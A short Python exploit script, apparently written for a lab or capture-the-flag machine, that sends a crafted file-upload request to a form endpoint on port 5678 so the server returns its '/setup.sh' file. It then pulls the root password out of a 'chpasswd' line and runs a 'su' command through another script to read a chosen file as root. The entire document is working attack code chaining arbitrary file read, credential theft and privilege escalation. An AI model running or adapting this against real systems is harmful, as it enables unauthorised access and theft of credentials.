"""Derive a one-time root test from the setup script read on this lab VM."""

import re
import sys
import requests


host = sys.argv[1]
path = sys.argv[2]
workflow_script = sys.argv[3]
token_path = sys.argv[4]
body = {"files": {"field-0": {"filepath": "/setup.sh", "originalFilename": "document.txt", "mimetype": "text/plain", "size": 1}}}
response = requests.post(f"http://{host}:5678/form/file-processor", json=body, timeout=15)
response.raise_for_status()
match = re.search(r"echo 'root:([^']+)' \| chpasswd", response.text)
if not match:
    raise RuntimeError("Password line absent from setup script")
password = match.group(1)
command = f"printf '%s\\n' '{password}' | su -c 'cat {path}' root"
import subprocess

subprocess.run([sys.executable, workflow_script, host, token_path, command], check=True)
